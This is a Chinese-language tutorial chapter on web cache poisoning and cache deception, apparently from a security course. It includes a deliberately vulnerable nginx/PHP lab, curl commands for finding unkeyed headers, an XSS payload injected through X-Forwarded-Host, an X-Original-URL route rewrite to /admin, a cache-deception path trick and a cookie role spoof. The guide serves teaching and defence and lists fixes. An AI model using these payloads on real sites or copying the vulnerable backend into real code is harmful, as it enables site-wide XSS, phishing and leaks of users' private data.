Web 缓存投毒与缓存欺骗
========================================

本节导学
----------------------------------------
- 学完能做到：分清“缓存投毒”与“缓存欺骗”是两件事，用 ``X-Cache`` 判断命中，用一个未键控的请求头把恶意内容写进缓存，再让另一个客户端取到它。
- 前置知识：HTTP 缓存头与反向代理的基本行为（见 basic/web）、Host 与 ``X-Forwarded-*`` 头的用途（见 vuln/middleware）。
- 真实工作中的位置：缓存层是整个站点共享的，一次投毒影响所有用户，且能绕过针对单个请求的防御。赏金项目里它属于“影响面大、复现门槛中等”的一类。

原理
----------------------------------------
反向代理用“缓存键”决定一份响应能不能复用。键通常只有 URL，而响应内容往往还取决于别的输入：``Host``、``X-Forwarded-Host``、``X-Forwarded-Scheme``、``Cookie``、``User-Agent``、查询参数。凡是“参与生成响应但没有参与生成缓存键”的输入，都叫未键控输入（unkeyed input）。

类比：快递柜按取件码存包，柜门只认“最后一个放进去的人”。你用小票上的码存一个假包裹，下一个人用同一码取到的就是你的包裹。

两类问题必须分清：
- 缓存投毒（poisoning）：让缓存存下我构造的响应，影响所有后续用户。
- 缓存欺骗（deception）：让缓存把本该私有的响应（含我的个人信息）当成公共资源存下来，之后别人能取到。

因果链：
1. 缓存键只取 URL，未键控头参与响应生成。
2. 攻击者带上恶意头请求一次，缓存把这个响应按 URL 存下来。
3. 后续用户请求同一 URL，直接拿到毒化后的响应。
4. 若毒化内容是脚本或跳转，就变成全站范围的 XSS 或钓鱼。

缓存欺骗的成因略有不同：路径被“多解析了一段”。``/home.php/non-existent.css`` 在缓存看来是一个 css 文件，值得缓存；在应用看来仍然执行 ``home.php`` 并返回个人信息。两个条件同时成立才构成欺骗。

分类与判断
----------------------------------------
按位置分：CDN 边缘、反向代理（Nginx/Varnish）、框架级缓存、浏览器缓存。判据是响应里有 ``X-Cache: HIT``、``CF-Cache-Status: HIT``、``Age`` 递增。

按未键控输入分：请求头（最常见）、Cookie、查询参数被忽略、路径与扩展名、``Host`` 与端口写法差异。

按后果分：存储型 XSS、开放重定向、缓存欺骗泄露个人信息、缓存放大（一个请求造成大量回源）。

判据一句话：同一个 URL，加一个头之后响应变了，而缓存状态仍然是 HIT——这个头就是未键控的。

前置知识速查
----------------------------------------
1. 命中标识：``X-Cache``、``X-Cache-Status``、``CF-Cache-Status``、``Age``、``Via``。
2. 缓存破坏参数：在 URL 后加 ``?cb=RANDOM``，保证拿到的是“新鲜响应”而不是旧的缓存。
3. 常见未键控头：``X-Forwarded-Host``、``X-Forwarded-Scheme``、``X-Host``、``X-Original-URL``、``X-Rewrite-URL``、``X-Forwarded-Port``。
4. 回源链路：有的站点是多层缓存，边缘一层、区域一层，投毒要打到你验证的那一层。
5. 缓存规则：多数 CDN 只缓存特定扩展名（``.css``、``.js``、``.png``），这条规则既是被利用点，也是防御点。

环境准备
----------------------------------------
起一个带缓存的反向代理与一个会把请求头拼进页面的后端：

::

    # nginx.conf 关键片段
    proxy_cache_path /tmp/c levels=1:2 keys_zone=c:10m;
    server {
      listen 80;
      location / {
        proxy_cache c;
        proxy_cache_valid 200 60s;
        proxy_cache_key "$scheme$host$request_uri";
        proxy_pass http://back:80;
        add_header X-Cache $upstream_cache_status;
      }
    }

::

    # back.php：把 X-Forwarded-Host 拼进页面，模拟“用头生成链接”
    <?php header('X-Backend: 1');
    echo '<a href="https://' . $_SERVER['HTTP_X_FORWARDED_HOST'] . '/login">登录</a>';
    ?>

判据：``curl -sI http://TARGET/`` 第一次是 ``MISS``、第二次是 ``HIT``，说明缓存生效。

分步实操
----------------------------------------
Step 1：确认某条 URL 被缓存
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先找到“会被缓存”的路径，再谈投毒。

::

    curl -sI http://TARGET/ | grep -i "x-cache\|age"
    curl -sI http://TARGET/ | grep -i "x-cache\|age"
    curl -sI "http://TARGET/index.php?cb=RANDOM" | grep -i x-cache

应看到：前两次依次是 MISS 与 HIT；带 ``cb`` 参数的是 MISS。
判读：只有 HIT 的路径才值得继续。静态资源（css/js/png）通常必缓存，动态页面要看站点配置。

Step 2：找出未键控的头
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：逐个改头，看响应是否变化，同时看缓存状态是否仍为 HIT。

::

    curl -s -H "X-Forwarded-Host: ATTACKER_HOST" http://TARGET/ | grep -i "href"
    curl -s -H "X-Forwarded-Scheme: http" http://TARGET/ | grep -i "location\|href"
    curl -s -H "X-Host: ATTACKER_HOST" http://TARGET/ | grep -i "href"

应看到：响应里的链接或跳转目标变成了 ``ATTACKER_HOST``。
判读：响应变了但缓存键没变，就是未键控。把“变了的头”与“命中状态”一起记录，这是后面能投毒的前提。

Step 3：投毒并验证影响
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先毒化，再用一个“干净”的客户端取一次。

::

    # 1. 毒化：带上恶意头，同时用 cache buster 确保这次是 MISS 并写入缓存
    curl -s -H "X-Forwarded-Host: ATTACKER_HOST" "http://TARGET/?cb=1" >/dev/null

    # 2. 验证：不带恶意头，直接用同一条 URL 取
    curl -s "http://TARGET/?cb=1" | grep -i "href"

    # 3. 再确认缓存状态
    curl -sI "http://TARGET/?cb=1" | grep -i x-cache

应看到：第二次（不带恶意头）返回的仍是 ``ATTACKER_HOST``，且状态为 HIT。
判读：这一步成立才叫“投毒成功”。如果第 2 步变回了正常链接，说明这个头被算进了缓存键，或者缓存不存带查询参数的 URL。

Step 4：把投毒变成可执行影响
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：让毒化内容不只是“链接变了”。

::

    # 通过 X-Forwarded-Host 注入脚本（目标把该头拼进 HTML 时）
    X-Forwarded-Host: ATTACKER_HOST"><script>alert(document.domain)</script>

    # 通过 X-Forwarded-Scheme 触发跳转，把用户导到自己的站点
    X-Forwarded-Scheme: http

    # 通过 X-Original-URL / X-Rewrite-URL 改写路由
    X-Original-URL: /admin

应看到：缓存里存下的是带脚本或跳转的响应，任何用户访问都会命中。
判读：影响面判断要看“这条 URL 有多少人访问”，而不是你自己能不能弹窗。

Step 5：缓存欺骗（路径技巧）
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：让私有页面被当成静态资源缓存下来。

::

    # 浏览器请求这个“不存在的 css”
    GET /home.php/non-existent.css HTTP/1.1
    Host: TARGET

    # 应用按路径前缀执行 home.php，返回含个人信息的页面
    # 缓存按扩展名 .css 判定可缓存，把它存成静态文件

应看到：响应内容是个人信息（``Content-Type: text/html``），但缓存状态是 HIT；换个浏览器/无痕窗口访问同一 URL 仍能看到这份内容。
判读：成立需要两个条件同时满足——缓存按扩展名判定且忽略缓存头、访问不存在的路径时应用回退到 ``home.php`` 的内容。修复只需破坏其中一个条件。

Step 6：Cookie 与参数方向的未键控
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：有时缓存键忽略 Cookie，于是“登录态”也被缓存共享。

::

    curl -s -b "role=admin" http://TARGET/profile | grep -i admin
    curl -s http://TARGET/profile | grep -i admin     # 不带 Cookie 也拿到 admin 内容

应看到：不带 Cookie 的请求返回了带权限的内容，且 ``X-Cache: HIT``。
判读：这是最严重的一类——缓存把“某人的登录态响应”当成公共资源。判据仍是“别人的身份 + 我的内容”。

验证与判读
----------------------------------------
成功的证据链：命中可确认（HIT）→ 未键控可确认（改头后响应不同）→ 影响可复现（干净客户端取到毒化内容）。
失败时先查三件事：这条 URL 到底缓存不缓存（换静态资源试）、缓存键是否包含了你改的那个头（换别的头试）、有没有多层缓存（边缘 HIT 不代表源站也 HIT）。

常见坑
----------------------------------------
- 一直看到 MISS：URL 带随机参数或 Cookie，被缓存规则排除，先用纯路径测。
- 投毒成功但自己刷新又是正常页：看到的是本地浏览器缓存，改用 ``curl`` 或强制无缓存。
- 只在一条 URL 上成功：换路径、换参数顺序再试，确认不是偶然。
- 忽略 ``Vary``：响应带 ``Vary: User-Agent`` 时，缓存按 UA 分桶，投毒只影响同 UA 的人。
- 把缓存欺骗当成投毒：前者泄露的是受害者自己的数据，后者影响所有人，报告里要写清。

练习
----------------------------------------
1. 在本地环境里找出一个未键控头，并给出“改头前后 + 缓存状态”的三条证据。
2. 用 ``X-Forwarded-Host`` 投毒出一次存储型 XSS，并说明为什么它能绕过针对单个请求的过滤。
3. 构造一个缓存欺骗 URL，让个人信息页被存成静态资源，并说明成立的两个条件。
4. 设计一条缓存规则，同时挡住投毒与欺骗，并指出它对性能的影响。
5. 说明 ``Vary`` 头在什么情况下会让投毒失效，又在什么情况下会带来新的缓存放大风险。

小结
----------------------------------------
原理是“缓存键小于响应依赖的输入集合”，判据是“改头后响应变了而缓存仍为 HIT”，动作是“确认命中 → 找未键控头 → 投毒 → 换客户端验证”。
修复主线：缓存键覆盖所有影响响应的输入、可疑头在边缘直接剥掉、只缓存明确可公共复用的响应。

参考链接
----------------------------------------
- `PortSwigger Web cache deception <https://portswigger.net/web-security/web-cache-deception>`_
- `PortSwigger Practical web cache poisoning <https://portswigger.net/research/practical-web-cache-poisoning>`_
- `OWASP Web Cache Poisoning <https://owasp.org/www-community/attacks/Web_Cache_Poisoning>`_